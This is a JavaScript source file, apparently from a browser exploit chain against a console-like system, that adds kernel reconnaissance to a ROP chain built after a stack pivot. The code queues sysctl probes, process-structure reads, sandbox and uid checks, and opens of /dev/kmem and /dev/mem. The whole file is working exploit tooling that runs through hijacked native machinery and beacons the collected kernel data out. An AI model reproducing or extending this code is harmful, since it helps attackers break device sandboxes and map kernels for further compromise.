//#region Kernel Recon — batched syscall-surface experiment (read-only)
// Post-verdict native_call is unreliable (the pivot pass leaves the stage
// machine spent: capture guards on a stale saved-return). So the recon rides
// INSIDE the pivot pass instead: poc_run() is wrapped to append every recon
// syscall to the batched ROP chain, which boot.js executes while the
// machinery is healthy. Every result lands at RESULT_OFF + i*8 and all
// buffers live in the stage heap; recon_report() then reads them back with
// the plain stage DataView — zero native machinery after the verdict, so
// the report can never fault the chain.
//
// Index contract: boot.js builds calls = [getpid] + poc_run() and stores each
// call's rax at RESULT_OFF + i*8. KRECON_METAS[i] describes calls[i], so
// METAS[0] = pid (boot's own getpid), METAS[1] = the notify request, and the
// recon requests follow.
//
// Read-only discipline: sysctl size probes + reads, getuid/sandbox,
// O_RDONLY opens that are never read from and left to the OS. A bad pointer
// or missing node returns errno, never a crash.
//
// Beacon tags: KRECON-REPORT / KRECON-DONE, flushed per group.

const KRECON_TOPLEVEL = 32; // sysctl top-level nodes mapped
const KRECON_KERNSUB = 32; // CTL_KERN second-level nodes mapped
const KRECON_PROCSUB = 24; // KERN_PROC subnodes mapped against pid 0

const KRECON_REQUESTS = [];
const KRECON_METAS = [];
const KRECON_ORIGINAL_POC_RUN = typeof poc_run === 'function' ? poc_run : null;

function krecon_ename(errno) {
  const names = { 1: 'EPERM', 2: 'ENOENT', 9: 'EBADF', 12: 'ENOMEM', 13: 'EACCES', 14: 'EFAULT', 22: 'EINVAL', 34: 'ERANGE', 78: 'ENOSYS' };
  return names[errno] || 'e' + errno;
}

function krecon_mib(values) {
  const mib = malloc(values.length * 4);
  for (let i = 0; i < values.length; i++) write32(mib + i * 4, values[i]);
  return mib;
}

function krecon_req(rax, args, meta) {
  KRECON_REQUESTS.push({ rax: rax, address: native_context.targets.syscall_wrapper, args: args });
  KRECON_METAS.push(meta);
}

// Existence/size probe: old=NULL with a real oldlenp slot the kernel fills.
function krecon_probe(mib_values, name) {
  const mib = krecon_mib(mib_values);
  const size = malloc(8);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, 0, size, 0, 0], { kind: 'probe', name: name, size: size });
}

// Node read with a preallocated buffer wired to oldlenp at build time.
function krecon_read(mib_values, buf_size, meta) {
  const mib = krecon_mib(mib_values);
  const buf = malloc(buf_size);
  const size = malloc(8);
  write64(size, buf_size);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, buf, size, 0, 0], {
    kind: meta.kind,
    name: meta.name,
    buf: buf,
    len: buf_size,
  });
}

function krecon_string_arg(text) {
  const bytes = new TextEncoder().encode(String(text));
  const buf = malloc(bytes.length + 1);
  const offset = buf - native_context.stage.backing;
  for (let i = 0; i < bytes.length; i++) stage_view.setUint8(offset + i, bytes[i]);
  stage_view.setUint8(offset + bytes.length, 0);
  return { buf: buf, len: bytes.length };
}

//#region plan builder — runs at pivot-pass time inside healthy machinery
function recon_plan() {
  KRECON_REQUESTS.length = 0;
  KRECON_METAS.length = 0;

  // index 0 belongs to boot.js getpid — claim its slot for the report
  KRECON_METAS.push({ kind: 'val', name: 'pid' });

  // the original POC notification (unchanged behavior)
  if (KRECON_ORIGINAL_POC_RUN) {
    for (const request of KRECON_ORIGINAL_POC_RUN()) {
      KRECON_REQUESTS.push(request);
      KRECON_METAS.push({ kind: 'skip', name: 'notify' });
    }
  }

  // identity
  krecon_req(SYSCALL.getuid, [], { kind: 'val', name: 'uid' });
  krecon_req(SYSCALL.is_in_sandbox, [], { kind: 'val', name: 'sandbox' });

  // firmware via kern.sdk_version: translate then read, in one chain —
  // the translate writes the 2-word MIB the read consumes right after.
  const fw_name = krecon_string_arg('kern.sdk_version');
  const fw_mib = malloc(8);
  const fw_xlen = malloc(8);
  write64(fw_xlen, 0x70);
  krecon_req(SYSCALL.sysctl, [0x300000000, 2, fw_mib, fw_xlen, fw_name.buf, fw_name.len], { kind: 'skip', name: 'fw-translate' });
  const fw_buf = malloc(8);
  const fw_len = malloc(8);
  write64(fw_len, 8);
  krecon_req(SYSCALL.sysctl, [fw_mib, 2, fw_buf, fw_len, 0, 0], { kind: 'fw', name: 'fw', buf: fw_buf, len: 8 });

  // kernel memory strings — the build string is FW-verification evidence
  krecon_read([1, 1], 0x80, { kind: 'text', name: 'ostype' });
  krecon_read([1, 2], 0x80, { kind: 'text', name: 'osrelease' });
  krecon_read([1, 4], 0x200, { kind: 'text', name: 'version' });
  krecon_read([1, 3], 8, { kind: 'u32', name: 'osrevision' });
  krecon_read([1, 21], 16, { kind: 'hex', name: 'boottime' });

  // top-level sysctl map
  for (let node = 0; node < KRECON_TOPLEVEL; node++) krecon_probe([node], 'top' + node);

  // CTL_KERN second-level map
  for (let k = 1; k <= KRECON_KERNSUB; k++) krecon_probe([1, k], 'kern' + k);

  // KERN_PROC subnode map against pid 0 (swapper exists every boot)
  for (let x = 0; x < KRECON_PROCSUB; x++) krecon_probe([1, 14, x, 0], 'proc' + x);

  // KERN_PROC_ALL: real kernel proc-structure read if retail allows it
  krecon_read([1, 14, 0], 0x1000, { kind: 'hex', name: 'procall' });

  // swapper kinfo_proc: raw struct layout reference
  krecon_read([1, 14, 1, 0], 0x600, { kind: 'hex', name: 'kinfo0' });

  // kernel-interesting device nodes: open only, never read, fd stays open
  for (const dev of ['/dev/klog', '/dev/kmem', '/dev/mem']) {
    const path = krecon_string_arg(dev);
    krecon_req(SYSCALL.open, [path.buf, O_RDONLY, 0], { kind: 'val', name: 'open:' + dev });
  }
}
//#endregion

// Wrap poc_run: the recon syscalls execute inside the pivot chain. Called
// exactly once per page load by boot.js at the pivot pass. Return order:
// [notify, ...recon] — boot.js prepends getpid, so the final calls array is
// [getpid, notify, ...recon] and KRECON_METAS[i] describes calls[i] 1:1.
function poc_run() {
  const base = KRECON_ORIGINAL_POC_RUN ? KRECON_ORIGINAL_POC_RUN() : [];
  recon_plan(); // KRECON_REQUESTS/METAS = recon-only after the pid slot

  // reassemble so calls[i] <-> METAS[i]: [pid] + [skip per base] + recon metas
  const metas = [KRECON_METAS[0]];
  const combined = [];
  for (const request of base) {
    combined.push(request);
    metas.push({ kind: 'skip', name: 'notify' });
  }
  for (let i = 1; i < KRECON_METAS.length; i++) {
    combined.push(KRECON_REQUESTS[i - 1]);
    metas.push(KRECON_METAS[i]);
  }

  KRECON_REQUESTS.length = 0;
  for (const request of combined) KRECON_REQUESTS.push(request);
  KRECON_METAS.length = 0;
  for (const meta of metas) KRECON_METAS.push(meta);
  return combined;
}

//#region report — post-verdict, stage-DataView only, zero native machinery
function krecon_stage_hex(buf, length) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < length; i++) {
    out += stage_view.getUint8(offset + i).toString(16).padStart(2, '0');
    if (i % 4 === 3) out += ' ';
  }
  return out.trimEnd();
}

function krecon_stage_string(buf, limit) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < limit; i++) {
    const byte = stage_view.getUint8(offset + i);
    if (!byte) break;
    out += String.fromCharCode(byte);
  }
  return out;
}

function krecon_stage_u32(buf, plus) {
  return stage_view.getUint32(buf - native_context.stage.backing + (plus || 0), true);
}

function krecon_result(index) {
  const low = stage_view.getUint32(RESULT_OFF + index * 8, true);
  const high = stage_view.getUint32(RESULT_OFF + index * 8 + 4, true);
  if (low === CHAIN_SENTINEL_LO && high === CHAIN_SENTINEL_HI) return null;
  return BigInt.asIntN(64, (BigInt(high) << 32n) | BigInt(low));
}

function recon_report() {
  const group = [];
  let pid = 'unknown';

  const flush = () => {
    if (!group.length) return;
    beacon('KRECON-REPORT', group.join('|'));
    flush_beacons();
    group.length = 0;
  };

  for (let i = 0; i < KRECON_METAS.length; i++) {
    const meta = KRECON_METAS[i];
    const result = krecon_result(i);
    if (meta.kind === 'skip') continue;

    if (result === null) {
      group.push(meta.name + '=NOTEXEC');
      continue;
    }
    const signed = Number(result);
    const err = signed < 0 ? 'errno=' + -signed + '(' + krecon_ename(-signed) + ')' : null;
    const okval = '0x' + result.toString(16);

    if (meta.kind === 'val') {
      if (meta.name === 'pid') {
        pid = String(signed);
        group.push('pid=' + pid);
      } else {
        group.push(meta.name + '=' + (err || okval));
      }
      if (group.length >= 8) flush();
    } else if (meta.kind === 'probe') {
      if (signed < 0) group.push(meta.name + '=' + err);
      else {
        const size = Number(BigInt.asIntN(64, krecon_probe_size(meta.size)));
        group.push(meta.name + '=ok' + (size ? ':sz' + size : ''));
      }
      if (group.length >= 10) flush();
    } else if (meta.kind === 'text') {
      group.push(meta.name + '=' + (err || krecon_stage_string(meta.buf, 240).slice(0, 240)));
      if (meta.name === 'version') flush();
      else if (group.length >= 4) flush();
    } else if (meta.kind === 'u32') {
      group.push(meta.name + '=' + (err || String(krecon_stage_u32(meta.buf, 0))));
    } else if (meta.kind === 'fw') {
      if (err) {
        group.push('fw=' + err);
      } else {
        const raw = krecon_stage_u32(meta.buf, 0);
        const bcd = (x) => (x >> 4) * 10 + (x & 0x0f);
        group.push('fw=' + bcd((raw >> 24) & 0xff) + '.' + String(bcd((raw >> 16) & 0xff)).padStart(2, '0'));
      }
    } else if (meta.kind === 'hex') {
      const length = Math.min(meta.len, meta.name === 'kinfo0' ? 96 : 64);
      group.push(meta.name + '=' + (err || krecon_stage_hex(meta.buf, length)));
      flush();
    }
  }
  flush();
  beacon('KRECON-DONE', 'requests=' + KRECON_METAS.length + '|pid=' + pid);
  flush_beacons();
}

function krecon_probe_size(slot) {
  const offset = slot - native_context.stage.backing;
  return BigInt(stage_view.getUint32(offset, true)) | (BigInt(stage_view.getUint32(offset + 4, true)) << 32n);
}
//#endregion
